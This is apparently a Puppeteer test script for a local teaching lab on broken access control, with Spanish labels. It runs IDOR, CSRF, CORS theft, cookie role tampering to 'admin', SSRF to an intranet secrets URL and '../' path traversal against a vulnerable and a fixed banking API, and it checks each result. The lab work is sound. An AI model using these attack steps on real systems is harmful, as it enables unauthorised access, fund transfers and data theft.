// Runs the same attacks in a real browser against both APIs and compares them.
// Only targets the local lab. Run with the lab already up: npm run attacks
const puppeteer = require('puppeteer-core');

const PASSWORD = process.env.DEMO_PASSWORD || 'demo1234';
const CHROME = process.env.CHROME_PATH || '/usr/bin/google-chrome';
const ATTACKER = 'http://localhost:4000';
const pause = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

// [scenario, expected on vulnerable, expected on fixed]
const SCENARIOS = [
  ['Ver la cuenta de otro usuario (IDOR)', '200 saldo de bruno', '404'],
  ['Transferir sin token CSRF', '200', '403'],
  ['Leer datos desde el sitio atacante (CORS)', 'datos leídos', 'bloqueado'],
  ['Transferencia forzada por el atacante (CSRF)', 'saldo cambia', 'saldo intacto'],
  ['Cerrar la sesión con GET desde otro sitio', 'sesión cerrada', 'sesión abierta'],
  ['Sacar dinero de la cuenta de otro', '200', '404'],
  ['Sin iniciar sesión, abrir la administración', '200', '401'],
  ['Cliente entra a la lista de usuarios', '200', '403'],
  ['Cambiar la cookie a role=admin', '200', '403'],
  ['SSRF: leer un secreto de la intranet', 'secreto leído', '400'],
  ['Path traversal: leer un archivo interno', 'archivo leído', '404'],
  ['Buscar destinatario', 'cédula y saldo', 'datos mínimos'],
  ['Importar un comprobante (uso legítimo)', '200', '200'],
  ['Descargar su estado de cuenta (legítimo)', '200', '200'],
  ['Administrador lista usuarios (legítimo)', '200', '200'],
  ['Ver la cuenta propia (uso legítimo)', '200', '200'],
  ['Transferir con token (uso legítimo)', '200', '200'],
];

async function waitFor(url) {
  for (let i = 0; i < 60; i++) {
    try {
      await fetch(url);
      return;
    } catch {
      await pause(1000);
    }
  }
  throw new Error(`Sin respuesta en ${url}. ¿Está levantado el laboratorio?`);
}

async function attack(port, target) {
  const api = `http://localhost:${port}`;
  await waitFor(`${api}/api/csrf`);
  const browser = await puppeteer.launch({ executablePath: CHROME, headless: true });
  try {
    const page = await browser.newPage();
    await page.goto(`${api}/api/csrf`);

    const call = (path, form, withToken = true) => page.evaluate(async (path, form, withToken) => {
      const options = { headers: {}, redirect: 'manual' };
      if (form) {
        const csrf = await (await fetch('/api/csrf')).json();
        if (withToken && csrf.token) options.headers[csrf.headerName] = csrf.token;
        options.method = 'POST';
        options.body = new URLSearchParams(form);
      }
      const response = await fetch(path, options);
      const body = response.headers.get('content-type')?.includes('json') ? await response.json() : null;
      return { status: response.status, body };
    }, path, form, withToken);

    const balance = async () => (await call('/api/me')).body?.balance;

    const anonymous = await call('/api/admin/users');
    const login = await call('/login', { username: 'ana', password: PASSWORD });
    if (login.status !== 200) throw new Error('No se pudo iniciar sesión: revise DEMO_PASSWORD');

    const own = await call('/api/accounts/1');
    const foreign = await call('/api/accounts/2');
    const legit = await call('/api/transfers', { to: 2, amount: 10 });
    const forged = await call('/api/transfers', { to: 2, amount: 1 }, false);

    const attacker = await browser.newPage();
    await attacker.goto(`${ATTACKER}/${target}`);
    await attacker.click('#steal');
    await pause(1200);
    const loot = await attacker.$eval('#loot', (element) => element.textContent);

    const before = await balance();
    await attacker.click('#claim');
    await pause(1500);
    const after = await balance();

    // A GET to /logout launched from the attacker's origin, carrying the cookie
    await attacker.goto(`${ATTACKER}/${target}`);
    await attacker.evaluate((url) => { location.href = url; }, `${api}/logout`);
    await pause(1200);
    const session = await call('/api/me');

    // The session was closed on the vulnerable API: log in again for the next cases
    await page.goto(`${api}/api/csrf`);
    await call('/login', { username: 'ana', password: PASSWORD });
    const importFrom = (url) => call('/api/receipts/import', { url });
    const statement = (file) => call(`/api/statements?file=${encodeURIComponent(file)}`);

    const stolen = await call('/api/transfers', { from: 2, to: 1, amount: 5 });
    const users = await call('/api/admin/users');
    // Same as editing the cookie in the browser's developer tools
    await page.setCookie({ name: 'role', value: 'admin', domain: 'localhost', path: '/' });
    const audit = await call('/api/admin/audit');
    const secret = await importFrom('http://intranet:8000/admin/secrets');
    const receipt = await importFrom('http://receipts:8000/receipts/1001');
    const notes = await statement('../internal-notes.txt');
    const ownStatement = await statement('ana-2026-11.txt');
    const recipient = (await call('/api/recipients?q=bruno')).body?.[0] ?? {};

    await call('/login', { username: 'admin', password: PASSWORD });
    const adminUsers = await call('/api/admin/users');

    return [
      foreign.status === 200 ? `200 saldo de ${foreign.body.owner}` : String(foreign.status),
      String(forged.status),
      loot.startsWith('200') ? 'datos leídos' : 'bloqueado',
      after === before ? 'saldo intacto' : 'saldo cambia',
      session.status === 401 ? 'sesión cerrada' : 'sesión abierta',
      String(stolen.status),
      String(anonymous.status),
      String(users.status),
      String(audit.status),
      secret.status === 200 ? 'secreto leído' : String(secret.status),
      notes.status === 200 ? 'archivo leído' : String(notes.status),
      'BALANCE' in recipient ? 'cédula y saldo' : 'datos mínimos',
      String(receipt.status),
      String(ownStatement.status),
      String(adminUsers.status),
      String(own.status),
      String(legit.status),
    ];
  } finally {
    await browser.close();
  }
}

(async () => {
  const vulnerable = await attack(8080, '');
  const fixed = await attack(8081, '?target=fixed');

  const row = (a, b, c, d) => console.log(`${a.padEnd(46)}${b.padEnd(22)}${c.padEnd(18)}${d}`);
  console.log(`\nLaboratorio A01:2025 (datos ficticios, Docker sobre WSL2) - ${new Date().toLocaleString('es-EC')}\n`);
  row('Escenario', 'Vulnerable :8080', 'Corregido :8081', '');
  console.log('-'.repeat(92));
  let unexpected = 0;
  SCENARIOS.forEach(([name, expectedVulnerable, expectedFixed], i) => {
    const ok = vulnerable[i] === expectedVulnerable && fixed[i] === expectedFixed;
    if (!ok) unexpected++;
    row(name, vulnerable[i], fixed[i], ok ? 'OK' : 'REVISAR');
  });
  console.log(unexpected ? `\n${unexpected} resultado(s) distinto(s) a lo esperado.` : '\nTodo como se esperaba.');
  process.exitCode = unexpected ? 1 : 0;
})().catch((error) => {
  console.error(error.message);
  process.exitCode = 1;
});
